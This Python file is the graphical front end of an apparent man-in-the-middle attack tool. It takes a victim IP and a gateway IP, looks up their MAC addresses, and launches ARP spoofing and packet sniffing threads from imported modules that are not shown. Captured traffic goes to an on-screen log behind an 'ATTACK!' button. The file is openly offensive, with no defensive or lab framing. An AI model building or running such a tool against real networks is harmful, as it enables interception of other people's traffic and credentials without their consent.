import customtkinter as tk
import arp_spoofing
import sniffer
import ipaddress
import threading
from tkinter import messagebox

class Application:
    def __init__(self):
        self.root = tk.CTk()
        self.root.geometry('320x420')
        self.root.title('MITM Attack')
        self.root.resizable(False, False)

        self.my_font = lambda size: tk.CTkFont(size=size, weight='bold', family='Ariel')

        # Title
        self.title_label = tk.CTkLabel(self.root, text='MITM Attack', font=self.my_font(25))
        self.title_label.pack(pady=10)

        self.input_frame = tk.CTkFrame(self.root, fg_color='#242424')
        self.input_frame.pack()

        # IP input fields
        self.target_ip_input = tk.CTkEntry(self.input_frame, placeholder_text='target ip', width=230, height=40)
        self.default_gateway_input = tk.CTkEntry(self.input_frame, placeholder_text='gateway ip', width=230, height=40)

        self.target_ip_input.pack()
        self.default_gateway_input.pack(pady=5)

        # Start attack button
        self.attack_button = tk.CTkButton(self.input_frame, command=self.attack_btn, text='ATTACK!', font=self.my_font(20), width=230, height=40)
        self.attack_button.pack(pady=8)

        # Log sniffer
        self.log = tk.CTkTextbox(self.root, width=230)
        self.log.pack(pady=20)

    
    def attack_btn(self):
        target_ip = self.target_ip_input.get()
        default_gateway = self.default_gateway_input.get()

        # Check for input validity
        if not self.is_valid_ip(target_ip) or not self.is_valid_ip(default_gateway):
            messagebox.showinfo('value not entered', "please enter a valid target ip and default gateway")
            return
        
        # Get mac addresses
        self.log.insert(tk.END, 'searching for MAC addresses...\n\n')
        self.log.update()

        target_mac = arp_spoofing.wait_till_mac_found(target_ip)
        gateway_mac = arp_spoofing.wait_till_mac_found(default_gateway)
        
        self.log.insert(tk.END, f'target mac: {target_mac}\ngateway mac: {gateway_mac}\n\nMITM started!\n\n')
        self.log.update()

        # Start the MITM
        threading.Thread(target=arp_spoofing.start, args=(target_ip, default_gateway, target_mac, gateway_mac), daemon=True).start()

        # Start sniffing
        threading.Thread(target=sniffer.sniff, args=('Ethernet', self.log), daemon=True).start()

        self.log.insert(tk.END, 'sniffing started!\n\n')
        self.log.update()

        
        # change the button
        self.attack_button.configure(command=self.stop_attack, text='STOP', fg_color='tomato', hover_color='tomato3')
    
    def stop_attack(self):
        arp_spoofing.stop()
        sniffer.stop()
        
        self.log.delete('0.0', tk.END)
        self.log.update()

        self.attack_button.destroy()
        self.attack_button = tk.CTkButton(self.input_frame, command=self.attack_btn, text='ATTACK!', font=self.my_font(20), width=230, height=40)
        self.attack_button.pack(pady=8)

    
    def is_valid_ip(self, ip):
        try:
            ipaddress.ip_address(ip)
            return True
        except ValueError:
            return False


    def start(self):
        tk.set_appearance_mode("Dark")
        self.default_gateway_input.insert(0, arp_spoofing.get_default_gateway())
        self.root.mainloop()
    


if __name__ == '__main__':
    app = Application()
    app.start()
